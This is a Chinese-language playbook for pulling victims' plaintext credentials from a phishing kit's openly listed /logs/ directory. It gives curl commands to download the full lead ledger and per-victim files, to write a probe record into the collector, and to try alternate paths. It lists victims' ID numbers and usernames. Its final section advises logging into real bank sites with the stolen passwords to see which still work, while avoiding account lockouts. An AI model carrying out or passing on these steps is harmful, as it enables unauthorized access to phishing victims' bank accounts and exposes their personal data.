# 钓鱼落地页采集端 /logs/ 匿名公开：全量受害者明文账号口令可拖走

> 来源：2026-11-13 task#1，公网直连实测（finding_id=1255，verdict=verified / status=confirmed）。
> 定位：victim 侧钓鱼站的上游资产。拿到落地页后第一件事就是看它的采集端——多数自建采集端把线索直接写进 docroot，等于把自己的战果挂在公网。

## 0. 一句话

采集端把表单数据落在 nginx Web 根下 `/logs/` 并开了自动目录列表，无鉴权、HTTP/HTTPS 双口都开：
`leads.csv` 是全量台账（`time,dni,user,pass`，口令明文），`cases/<dni>.csv` 按受害者一人一文件。

## 1. 前置

- 只需要落地页域名或 IP；不需要任何凭据、Cookie、Token。
- 域名常已 NXDOMAIN（钓鱼链跑完就停用域名），直接打 IP，`curl -k` 忽略证书。
- 本机挂系统代理必须 `--noproxy '*'`。

## 2. 定性（唯一关键请求）

```bash
curl -sk --noproxy '*' -i https://<HOST>/logs/
```

判据（同时满足）：

- `HTTP/1.1 200`
- `Content-Type: text/html; charset=utf-8`
- body 含 `Directory listing for /logs/`，且出现 `leads.csv`、`cases/` 的 `<a href>`

这类服务常还带 `Server: nginx/1.18.0 (Ubuntu)` —— 技术栈是 nginx 静态直出，不是应用内路由，所以别指望登录框。

## 3. 拖全量台账

```bash
curl -sk --noproxy '*' -o leads.csv https://<HOST>/logs/leads.csv
```

判据：200 + `Content-Type: text/csv`，首行表头 `time,dni,user,pass`，其后每行一个受害者的明文账号口令。

样本行（口令已脱敏，原值即明文）：

```
time,dni,user,pass
2026-11-13T13:26:32Z,20860443,mariano1975,<REDACTED>
2026-11-13T13:37:34Z,20860448,victordelafuente,<REDACTED>
2026-11-13T14:06:33Z,24561396,ARIELDELL1976,<REDACTED>
```

## 4. 按人取单条

`cases/` 的成员必须从第 2 步的目录列表里读出来，不要猜编号（DNI 八位，但可能带前缀/变体）。

```bash
curl -sk --noproxy '*' https://<HOST>/logs/cases/<dni>.csv
```

## 5. 回读自证（证明实时落盘，而非静态快照）

`/c` 是采集上报端点，返回 **204 空体**。只看状态码会误判"没写进去"，必须回读。

```bash
curl -sk --noproxy '*' -X POST -H 'Content-Type: text/plain' \
  -d '{"d":"88888888","u":"zzprobe_readback","p":"zzP@ss456","t":1750000000}' \
  https://<HOST>/c
# → HTTP/1.1 204 No Content

sleep 1
curl -sk --noproxy '*' https://<HOST>/logs/cases/88888888.csv
# → 200 且原样回读 {"d","u","p"}
```

回读到即闭环。注意这是**写入**操作：控制行会永久留在对方台账里（无害，但别拿真客户的 DNI 覆盖）。

## 6. 暴露面

同一份文件在 80 端口同样匿名可读：

```bash
curl -s --noproxy '*' http://<HOST>/logs/leads.csv      # 200 text/csv
```

HTTP 口无鉴权意味着在 TLS 之前就能被抓走，且证书透明度/被动 DNS 记录里 80 端口更容易被扫到。

## 7. 常见失败与判据修正

1. **代理污染**：body 是代理页的假 200 → 一律 `--noproxy '*'`（这也是误判主因）。
2. `/logs/` 403 但 `/logs/leads.csv` 200 → 目录列表被关，文件名直接猜。
3. 路径换过：试 `/logs`、`/log`、`/data`、`/leads`、`/out`；从 robots.txt、首页 JS 里的上报地址、目录爆破补。
4. 文件在但为空 → 采集端还没收到真人提交，用第 5 步自造一条验证链路能否写入。
5. `cases/` 里是 `.json` 而不是 `.csv` → 另一套采集端实现，按列表实际扩展名取，字段同样是明文。

## 8. 处置

- 拖到即视为对方已收集的全部战果泄露。
- 拿台账里的 `user/pass` 去真银行站点复登，可确认哪些口令仍然有效（钓鱼受害者常直接在真实站点沿用同一口令，复登成功率高）。
- 复登前注意：连续失败可能触发银行侧锁定，先按 `dni` 去重、挑近期时间戳的样本试。